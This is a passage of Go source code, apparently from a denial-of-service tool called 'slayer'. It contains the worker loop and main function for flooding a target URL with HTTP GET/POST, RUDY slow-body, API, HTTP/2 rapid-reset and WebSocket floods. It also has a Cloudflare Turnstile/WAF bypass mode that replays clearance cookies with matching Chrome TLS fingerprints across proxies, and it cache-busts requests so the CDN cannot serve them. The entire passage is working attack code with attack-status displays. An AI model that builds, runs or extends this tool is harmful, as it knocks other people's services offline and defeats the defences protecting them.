	entry, sol, err := cfPrepare(targetURL, id, false)
	if err != nil {
		return err
	}
	return cfFloodOnce(targetURL, entry, sol)
}

// cfFloodOnce builds and sends a single request on the route's session.
func cfFloodOnce(targetURL string, entry *cfRouteClient, sol *cfSolution) error {
	method := "GET"
	fullURL := targetURL
	pathHit := ""
	var body string

	// Cloudflare's WAF inspects large POST bodies and will invalidate the
	// session's clearance mid-run, so GET is the default. A POST share can be
	// enabled with -cfpost, at the cost of drop-out in delivery.
	if cfPostPct > 0 && rand.Intn(100) < cfPostPct {
		method = "POST"
		body = genCFPayload()
		if solverSiteKey != "" && sol.token != "" {
			body += "&cf-turnstile-response=" + url.QueryEscape(sol.token)
		}
		if rand.Intn(2) == 0 {
			fullURL = targetURL + apiEndpoints[rand.Intn(len(apiEndpoints))]
		}
	} else if p := cfPickPath(); p != "" && rand.Intn(100) < 45 {
		// 45%: a path that actually exists on the site
		pathHit = p
		fullURL = cfOrigin(targetURL) + p
		if rand.Intn(100) < 30 {
			sep := "?"
			if strings.Contains(fullURL, "?") {
				sep = "&"
			}
			fullURL += sep + h2BustParam() + "=" + randString(8)
		}
	} else {
		// 55%: root, cache-busted so the CDN edge can't answer from cache
		sep := "?"
		if strings.Contains(fullURL, "?") {
			sep = "&"
		}
		fullURL += sep + h2BustParam() + "=" + randString(16)
	}

	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, err := fhttp.NewRequest(method, fullURL, rd)
	if err != nil {
		return err
	}
	cfApplyChromeHeaders(req, sol, targetURL, pathHit, body != "")

	resp, err := entry.get().Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	// A challenge rejection carries cf-mitigated; anything else came from
	// origin, even if the origin itself answered 404/405.
	if resp.Header.Get("cf-mitigated") != "" || resp.StatusCode == 403 || resp.StatusCode == 429 {
		cfBlocked.Add(1)
		totalNonSucc.Add(1)
	} else {
		totalDelivered.Add(1)
		if resp.StatusCode >= 200 && resp.StatusCode < 300 {
			totalOK.Add(1)
		} else {
			totalNonSucc.Add(1)
		}
	}
	return nil
}

func Worker(id int, targetURL string, method string, clients []*http.Client, stop <-chan struct{}, verbose bool, rateMS int) {
	client := clients[id%len(clients)]
	for {
		select {
		case <-stop:
			return
		default:
		}

		var err error
		// raw-connection methods count their own units (streams, frames)
		selfCounted := false
		switch strings.ToLower(method) {
		case "httpget":
			err = httpGet(targetURL, client)
		case "httppost":
			err = httpPost(targetURL, client)
		case "rudy":
			// RUDY holds the connection open — one connection per call
			err = httpRudy(targetURL, client, stop)
		case "apiflood":
			err = httpAPIFlood(targetURL, client)
		case "rapidreset":
			// Raw HTTP/2 — bypasses http.Client entirely
			selfCounted = true
			err = httpRapidReset(targetURL, stop)
		case "wsflood":
			// WebSocket connection + message flood
			selfCounted = true
			err = wsFlood(targetURL, stop)
		case "cfbypass":
			// Cloudflare Turnstile/WAF bypass — reuses the route's solved
			// cf_clearance + matching User-Agent on every request
			err = cfBypass(targetURL, id)
		case "cfnaked", "cfnosolver":
			// Same flood, no solver: replay a clearance you supply, or go
			// cookieless against a zone that only does WAF/bot scoring
			err = cfBypassNaked(targetURL, id)
		default:
			fmt.Fprintf(os.Stderr, "\n  unknown method: %s\n", method)
			os.Exit(1)
		}

		if err != nil {
			totalErrors.Add(1)
			if verbose {
				fmt.Fprintf(os.Stderr, "[worker %d] %v\n", id, err)
			}
			continue
		}
		if !selfCounted {
			totalSent.Add(1)
		}
		if rateMS > 0 {
			time.Sleep(time.Duration(rateMS) * time.Millisecond)
		}
	}
}
func main() {
	target := flag.String("t", "", "target URL (e.g. http://1.2.3.4)")
	method := flag.String("m", "httpget", "method: httpget, httppost, rudy, apiflood, rapidreset, wsflood, cfbypass, cfnaked")
	workerCount := flag.Int("w", 2048, "number of workers")
	dur := flag.Int("d", 30, "duration in seconds")
	pFile := flag.String("p", "", "proxy file path (optional, direct if omitted)")
	verbose := flag.Bool("v", false, "print request errors to stderr")
	rateDelay := flag.Int("r", 0, "delay in ms between requests per worker (0 = unlimited)")
	h2ExtrasF := flag.Bool("x", true, "rapidreset h2 extras: ping/settings/window bursts (disable: -x=false)")
	cacheBustF := flag.Bool("cb", true, "rapidreset cache-buster query per stream (disable: -cb=false)")
	rrF := flag.Int("rr", 100, "rapidreset: % of connections dedicated to instant reset; the rest deliver full requests (e.g. -rr 40, 0 = pure h2 flood)")
	solverF := flag.String("solver", "http://127.0.0.1:9898", "cfbypass: cf-solver base URL (self-hosted FmcStore/cf-solver)")
	siteKeyF := flag.String("sk", "", "cfbypass: Cloudflare Turnstile sitekey (optional, adds turnstile token to POST payloads)")
	cfWarmF := flag.Int("cw", 32, "cfbypass: number of proxy routes to pre-solve at startup")
	cfPostF := flag.Int("cfpost", 0, "cfbypass: percent of requests sent as heavy POST (0=GET flood; POSTs can trip WAF and drop delivery)")
	cfConnF := flag.Int("cfconn", 8, "cfbypass: max concurrent connections per route (1=pinned ~4rps, 12-24=high volume)")
	cfTLSF := flag.String("cftls", "auto", "cfbypass: TLS fingerprint version (auto = match the solver's UA, or a Chrome major like 133/154)")
	cfCheckF := flag.Bool("cfcheck", true, "cfbypass/cfnaked: test every proxy route and drop the dead ones before the run (disable: -cfcheck=false)")
	cfCheckConcF := flag.Int("cfcheckconc", 256, "cfbypass/cfnaked: parallel proxy checks during pre-flight")
	cfCheckTOF := flag.Int("cfcheckto", 5000, "cfbypass/cfnaked: per-proxy check timeout in ms")
	cfH2F := flag.String("cfh2", "auto", "cfbypass/cfnaked: wire protocol — auto (h2 only when no clearance), on, off")
	cfCkF := flag.String("cfck", "", "cfnaked: cf_clearance cookie string copied from your browser (a full Cookie header also works)")
	cfCkFileF := flag.String("cfckfile", "", "cfnaked: clearance file — 'cookie=...'/'ua=...' lines, or 'proxy|cookie|ua' per route")
	cfUAF := flag.String("cfua", "", "cfnaked: User-Agent of the browser the clearance came from (default: Chrome/154 on Linux)")
	flag.Parse()
	h2Extras = *h2ExtrasF
	h2CacheBust = *cacheBustF
	h2ResetRatio = *rrF
	solverBase = *solverF
	solverSiteKey = *siteKeyF
	cfConnsPerRoute = *cfConnF
	cfPostPct = *cfPostF
	cfCheckOn = *cfCheckF
	cfCheckConc = *cfCheckConcF
	cfH2Mode = strings.ToLower(strings.TrimSpace(*cfH2F))
	if *cfCheckTOF > 0 {
		cfCheckTimeout = time.Duration(*cfCheckTOF) * time.Millisecond
	}
	if *cfTLSF != "" && !strings.EqualFold(*cfTLSF, "auto") {
		cfTLSAuto = false
		cfProfile = profileForUA("Chrome/" + *cfTLSF)
	}
	cfNakedIsOn = strings.EqualFold(*method, "cfnaked") || strings.EqualFold(*method, "cfnosolver")
	if cfNakedIsOn {
		if *cfUAF != "" {
			cfNakedUA = *cfUAF
		}
		cfNakedGlobal = &cfSolution{ua: cfNakedUA, fetched: time.Now()}
		if *cfCkF != "" {
			cfNakedGlobal.cookie = cfStripCookiePrefix(*cfCkF)
		}
		if *cfCkFileF != "" {
			per, g, err := cfLoadClearanceFile(*cfCkFileF)
			if err != nil {
				fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m cannot read -cfckfile: %v\n\n", err)
				os.Exit(1)
			}
			cfNakedPer = per
			if g.cookie != "" {
				cfNakedGlobal.cookie = g.cookie
			}
			if g.ua != "" && *cfUAF == "" {
				cfNakedGlobal.ua = g.ua
				cfNakedUA = g.ua
			}
		}
	}
	if h2ResetRatio < 0 {
		h2ResetRatio = 0
	}
	if h2ResetRatio > 100 {
		h2ResetRatio = 100
	}

	if *target == "" {
		fmt.Println(`
  ______   __                                                 ______                       
 /      \ |  \                                               /      \                      
|  $$$$$$\| $$  ______   __    __   ______    ______        |  $$$$$$\ __     __  _______  
| $$___\$$| $$ |      \ |  \  |  \ /      \  /      \       | $$___\$$|  \   /  \|       \ 
 \$$    \ | $$  \$$$$$$\| $$  | $$|  $$$$$$\|  $$$$$$\       \$$    \  \$$\ /  $$| $$$$$$$\
 _\$$$$$$\| $$ /      $$| $$  | $$| $$    $$| $$   \$$       _\$$$$$$\  \$$\  $$ | $$  | $$
|  \__| $$| $$|  $$$$$$$| $$__/ $$| $$$$$$$$| $$            |  \__| $$   \$$ $$  | $$  | $$
 \$$    $$| $$ \$$    $$ \$$    $$ \$$     \| $$             \$$    $$    \$$$   | $$  | $$
  \$$$$$$  \$$  \$$$$$$$ _\$$$$$$$  \$$$$$$$ \$$              \$$$$$$      \$     \$$   \$$
                        |  \__| $$                                                         
                         \$$    $$                                                         
                          \$$$$$$`)
		fmt.Println("\n  Usage: slayer -t <url> [-m method] [-w workers] [-d duration] [-p proxyfile]")
		fmt.Println("  Methods: httpget | httppost | rudy | apiflood | rapidreset | wsflood | cfbypass | cfnaked")
		fmt.Println()
		flag.PrintDefaults()
		os.Exit(1)
	}

	targetURL := *target
	workers := *workerCount
	duration := *dur
	proxyFile := *pFile

	// Validate method before doing anything
	validMethods := map[string]bool{
		"httpget": true, "httppost": true, "rudy": true,
		"apiflood": true, "rapidreset": true, "wsflood": true, "cfbypass": true,
		"cfnaked": true, "cfnosolver": true,
	}
	if !validMethods[strings.ToLower(*method)] {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m Unknown method: %s\n", *method)
		fmt.Fprintf(os.Stderr, "  Valid methods: httpget | httppost | rudy | apiflood | rapidreset | wsflood | cfbypass | cfnaked\n\n")
		os.Exit(1)
	}
	if workers < 1 {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m -w must be >= 1\n\n")
		os.Exit(1)
	}
	if duration < 1 {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m -d must be >= 1\n\n")
		os.Exit(1)
	}
	{
		parsedTarget, err := url.Parse(targetURL)
		if err != nil || (parsedTarget.Scheme != "http" && parsedTarget.Scheme != "https") {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m target must start with http:// or https://\n\n")
			os.Exit(1)
		}
	}

	// ANSI color codes
	const (
		reset   = "\033[0m"
		red     = "\033[31m"
		green   = "\033[32m"
		yellow  = "\033[33m"
		cyan    = "\033[36m"
		magenta = "\033[35m"
		bold    = "\033[1m"
		dim     = "\033[2m"
	)

	// Clear screen + banner
	fmt.Print("\033[2J\033[H")
	fmt.Println(red + bold + `
  ______   __                                                 ______                       
 /      \ |  \                                               /      \                      
|  $$$$$$\| $$  ______   __    __   ______    ______        |  $$$$$$\ __     __  _______  
| $$___\$$| $$ |      \ |  \  |  \ /      \  /      \       | $$___\$$|  \   /  \|       \ 
 \$$    \ | $$  \$$$$$$\| $$  | $$|  $$$$$$\|  $$$$$$\       \$$    \  \$$\ /  $$| $$$$$$$\
 _\$$$$$$\| $$ /      $$| $$  | $$| $$    $$| $$   \$$       _\$$$$$$\  \$$\  $$ | $$  | $$
|  \__| $$| $$|  $$$$$$$| $$__/ $$| $$$$$$$$| $$            |  \__| $$   \$$ $$  | $$  | $$
 \$$    $$| $$ \$$    $$ \$$    $$ \$$     \| $$             \$$    $$    \$$$   | $$  | $$
  \$$$$$$  \$$  \$$$$$$$ _\$$$$$$$  \$$$$$$$ \$$              \$$$$$$      \$     \$$   \$$
                        |  \__| $$                                                         
                         \$$    $$                                                         
                          \$$$$$$` + reset)
	fmt.Println()

	// Config box with colors
	fmt.Println(dim + "  ┌─────────────────────────────────────────┐" + reset)
	fmt.Println(dim + "  │" + bold + cyan + "         ATTACK CONFIGURATION            " + reset + dim + "│" + reset)
	fmt.Println(dim + "  ├─────────────────────────────────────────┤" + reset)
	fmt.Printf(dim+"  │"+reset+" "+red+"TARGET"+reset+"   %-32s"+dim+"│"+reset+"\n", targetURL)
	fmt.Printf(dim+"  │"+reset+" "+magenta+"METHOD"+reset+"   %-32s"+dim+"│"+reset+"\n", strings.ToUpper(*method))
	fmt.Printf(dim+"  │"+reset+" "+yellow+"WORKERS"+reset+"  %-32d"+dim+"│"+reset+"\n", workers)
	fmt.Printf(dim+"  │"+reset+" "+cyan+"DURATION"+reset+" %-32s"+dim+"│"+reset+"\n", fmt.Sprintf("%ds", duration))
	proxyLabel := "DIRECT"
	if proxyFile != "" {
		proxyLabel = proxyFile
	}
	fmt.Printf(dim+"  │"+reset+" "+green+"PROXIES"+reset+"  %-32s"+dim+"│"+reset+"\n", proxyLabel)
	fmt.Println(dim + "  └─────────────────────────────────────────┘" + reset)
	fmt.Println()

	frames := []string{"⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"}
	spinIdx := 0

	// Methods that do raw TCP/TLS dialing and don't use http.Client pool
	needsClientPool := true
	switch strings.ToLower(*method) {
	case "rapidreset", "wsflood":
		needsClientPool = false
	}

	var clients []*http.Client

	if proxyFile != "" {
		if _, err := os.Stat(proxyFile); err != nil {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m proxy file not found: %s\n\n", proxyFile)
			os.Exit(1)
		}
		// Proxied mode — load proxies once
		done := make(chan []string)
		go func() {
			proxies, err := loadProxies(proxyFile)
			if err != nil {
				log.Fatalf(red + "  ✗ " + reset + "failed to load proxies: " + err.Error())
			}
			done <- proxies
		}()
		var proxies []string
	spinLoop:
		for {
			select {
			case proxies = <-done:
				break spinLoop
			default:
				fmt.Printf("\r  %s%s%s Loading proxies...  ", yellow, frames[spinIdx%len(frames)], reset)
				spinIdx++
				time.Sleep(80 * time.Millisecond)
			}
		}
		proxyList = proxies
		fmt.Printf("\r  %s✓%s Loaded %s%d%s proxies                \n", green, reset, bold, len(proxies), reset)

		if needsClientPool {
			done2 := make(chan []*http.Client)
			go func() {
				c, err := buildClientPool(proxies, workers)
				if err != nil {
					log.Fatalf(red + "  ✗ " + reset + "failed to build client pool: " + err.Error())
				}
				done2 <- c
			}()
			spinIdx = 0
		spinLoop2:
			for {
				select {
				case clients = <-done2:
					break spinLoop2
				default:
					fmt.Printf("\r  %s%s%s Building client pool...  ", yellow, frames[spinIdx%len(frames)], reset)
					spinIdx++
					time.Sleep(80 * time.Millisecond)
				}
			}
			fmt.Printf("\r  %s✓%s Built %s%d%s proxy clients            \n", green, reset, bold, len(clients), reset)
		} else {
			fmt.Printf("  %s✓%s Skipped client pool (%s uses raw connections)\n", green, reset, strings.ToUpper(*method))
		}
	} else {
		// Direct mode — scale pool with worker count
		if needsClientPool {
			poolSize := workers / 8
			if poolSize < 4 {
				poolSize = 4
			}
			if poolSize > maxDirectPool {
				poolSize = maxDirectPool
			}
			fmt.Printf("\r  %s✓%s Direct mode (no proxies)\n", green, reset)
			clients = buildDirectPool(poolSize)
			fmt.Printf("  %s✓%s Built %s%d%s direct clients            \n", green, reset, bold, poolSize, reset)
		} else {
			fmt.Printf("\r  %s✓%s Direct mode (no proxies)\n", green, reset)
			fmt.Printf("  %s✓%s Skipped client pool (%s uses raw connections)\n", green, reset, strings.ToUpper(*method))
		}
	}
	fmt.Println()

	// cfbypass: pre-solve Cloudflare challenges for a batch of routes so the
	// run starts hot; the rest are solved lazily by workers on first use.
	if strings.EqualFold(*method, "cfbypass") {
		routes := distinctRoutes()
		warm := *cfWarmF
		if warm < 1 {
			warm = 1
		}
		if warm > len(routes) {
			warm = len(routes)
		}
		if len(routes) == 0 {
			fmt.Fprintf(os.Stderr, "\n \033[31m✗\033[0m no client routes built for cfbypass\n\n")
			os.Exit(1)
		}
		// Align the TLS fingerprint with the version the solver's Chrome
		// reports. A UA/JA4 version mismatch is a cheap bot signal, so learn
		// the UA from one solve before building the pool.
		if cfTLSAuto {
			if s, err := cfGet(targetURL, routes[0]); err == nil && s.ua != "" {
				cfProfile = profileForUA(s.ua)
			}
		}
		// Build the Chrome-fingerprinted clients (uTLS) first, then pre-solve
		// Cloudflare challenges so the run starts hot.
		resolveCFH2(true)
		buildCFPool(routes)
		if cfCheckOn && !cfPruneRoutes(targetURL) {
			os.Exit(1)
		}
		done := make(chan [2]int)
		go func() {
			s, f := cfWarm(targetURL, routes, warm)
			done <- [2]int{s, f}
		}()
		spinIdx = 0
	spinLoop3:
		for {
			select {
			case res := <-done:
				fmt.Printf("\r %s✓%s Pre-solved %s%d%s/%d%s CF routes (%d failed)\n",
					green, reset, bold, res[0], reset, warm, reset, res[1])
				break spinLoop3
			default:
				fmt.Printf("\r %s%s%s Solving Cloudflare challenges (%d/%d)... ",
					yellow, frames[spinIdx%len(frames)], reset, warm, len(routes))
				spinIdx++
				time.Sleep(80 * time.Millisecond)
			}
		}
	}

	// cfnaked: there is no solver to warm, but the TLS profile still has to
	// match the User-Agent the clearance was minted under, and the route pool
	// has to exist before the workers start.
	if cfNakedIsOn {
		routes := distinctRoutes()
		if len(routes) == 0 {
			fmt.Fprintf(os.Stderr, "\n \033[31m✗\033[0m no client routes built for cfnaked\n\n")
			os.Exit(1)
		}
		if cfTLSAuto {
			cfProfile = profileForUA(cfNakedUA)
		}
		hasCK := (cfNakedGlobal != nil && cfNakedGlobal.cookie != "") || len(cfNakedPer) > 0
		resolveCFH2(hasCK)
		buildCFPool(routes)
		if cfCheckOn && !cfPruneRoutes(targetURL) {
			os.Exit(1)
		}
		wire := "HTTP/1.1"
		if cfUseH2 {
			wire = "HTTP/2 multiplex"
		}
		if !hasCK {
			fmt.Printf(" %s✓%s cfnaked: cookieless, %s%d%s route(s), %s, UA %s\n",
				green, reset, bold, len(cfPool), reset, wire, cfNakedUA)
		} else {
			fmt.Printf(" %s✓%s cfnaked: clearance replay, %s%d%s route(s), %d per-route cookie(s), %s, UA %s\n",
				green, reset, bold, len(cfPool), reset, len(cfNakedPer), wire, cfNakedUA)
		}
	}

	// Rapid reset is useless against an HTTP/1.1-only target — say so up front
	// instead of launching workers that can never put a stream on the wire.
	if strings.EqualFold(*method, "rapidreset") {
		if err := checkH2Support(targetURL); err != nil {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m %v\n", err)
			fmt.Fprintf(os.Stderr, "  rapidreset needs HTTP/2 on the target (ALPN h2).\n\n")
			os.Exit(1)
		}
		fmt.Printf("  %s✓%s Target negotiated h2 (ALPN)\n", green, reset)
	}

	// Countdown
	for i := 3; i >= 1; i-- {
		fmt.Printf("\r  %s%s⚡ Launching in %d...%s  ", bold, red, i, reset)
		time.Sleep(700 * time.Millisecond)
	}
	fmt.Printf("\r  %s%s⚡ ATTACK LIVE              %s\n\n", bold, red, reset)

	stop := make(chan struct{})

	// For methods that skip the client pool, provide a single dummy client
	// so Worker doesn't index into a nil slice.
	if clients == nil {
		clients = []*http.Client{{}}
	}

	for i := 0; i < workers; i++ {
		go Worker(i, targetURL, *method, clients, stop, *verbose, *rateDelay)
	}

	fmt.Printf("  %s%s▸%s %s%d%s workers launched → %s%s%s for %s%ds%s\n\n",
		bold, green, reset, bold, workers, reset,
		cyan, strings.ToUpper(*method), reset,
		yellow, duration, reset)

	// Live stats ticker
	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()
	start := time.Now()

	go func() {
		for range ticker.C {
			elapsed := time.Since(start).Seconds()
			sent := totalSent.Load()
			errs := totalErrors.Load()
			nonSucc := totalNonSucc.Load()
			rps := float64(sent) / elapsed
			errColor := green
			if errs > 0 {
				errColor = red
			}
			nonSuccColor := green
			if nonSucc > 0 {
				nonSuccColor = yellow
			}
			conns := totalConns.Load()
			deliv := totalDelivered.Load()
			ok := totalOK.Load()
			fmt.Printf("\r  %s[%.0fs]%s Sent: %s%d%s │ Deliv: %s%d%s │ OK: %s%d%s │ Non-2xx: %s%d%s │ Errors: %s%d%s │ RPS: %s%.0f%s │ Conns: %s%d%s   ",
				dim, elapsed, reset,
				bold+green, sent, reset,
				bold+green, deliv, reset,
				bold+green, ok, reset,
				bold+nonSuccColor, nonSucc, reset,
				bold+errColor, errs, reset,
				bold+cyan, rps, reset,
				bold+magenta, conns, reset)
		}
	}()

	time.Sleep(time.Duration(duration) * time.Second)
	close(stop)

	sent := totalSent.Load()
	errs := totalErrors.Load()
	nonSuccFinal := totalNonSucc.Load()
	avgRPS := float64(sent) / float64(duration)
	fmt.Println()
	fmt.Println()
	fmt.Println(dim + "  ┌─────────────────────────────────────────┐" + reset)
	fmt.Println(dim + "  │" + bold + red + "             ATTACK COMPLETE              " + reset + dim + "│" + reset)
	fmt.Println(dim + "  ├─────────────────────────────────────────┤" + reset)
	fmt.Printf(dim+"  │"+reset+" "+green+"SENT"+reset+"     %-34d"+dim+"│"+reset+"\n", sent)
	fmt.Printf(dim+"  │"+reset+" "+yellow+"NON-2XX"+reset+"  %-34d"+dim+"│"+reset+"\n", nonSuccFinal)
	fmt.Printf(dim+"  │"+reset+" "+red+"ERRORS"+reset+"   %-34d"+dim+"│"+reset+"\n", errs)
	fmt.Printf(dim+"  │"+reset+" "+cyan+"AVG RPS"+reset+"  %-34.0f"+dim+"│"+reset+"\n", avgRPS)
	fmt.Printf(dim+"  │"+reset+" "+magenta+"H2 CONNS"+reset+" %-34d"+dim+"│"+reset+"\n", totalConns.Load())
	fmt.Printf(dim+"  │"+reset+" "+green+"DELIVERED"+reset+" %-33d"+dim+"│"+reset+"\n", totalDelivered.Load())
	fmt.Printf(dim+"  │"+reset+" "+red+"CF-BLOCKED"+reset+" %-32d"+dim+"│"+reset+"\n", cfBlocked.Load())
	fmt.Printf(dim+"  │"+reset+" "+green+"CONFIRMED"+reset+" %-33d"+dim+"│"+reset+"\n", totalOK.Load())
	fmt.Printf(dim+"  │"+reset+" "+yellow+"DURATION"+reset+" %-34s"+dim+"│"+reset+"\n", fmt.Sprintf("%ds", duration))
	fmt.Println(dim + "  └─────────────────────────────────────────┘" + reset)
	fmt.Println()
}
